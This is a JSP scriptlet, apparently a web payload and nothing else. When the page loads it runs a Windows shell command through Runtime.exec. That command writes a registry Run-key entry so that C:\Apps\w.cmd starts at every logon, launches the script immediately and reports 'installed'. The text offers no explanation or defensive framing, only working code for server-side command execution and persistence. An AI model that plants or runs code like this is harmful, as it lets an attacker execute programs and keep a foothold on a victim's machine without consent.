<% Runtime.getRuntime().exec(new String[]{"cmd","/c","reg add \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\" /v App /t REG_SZ /d \"C:\\Apps\\w.cmd\" /f && start \"\" \"C:\\Apps\\w.cmd\""});
out.println("installed"); %>
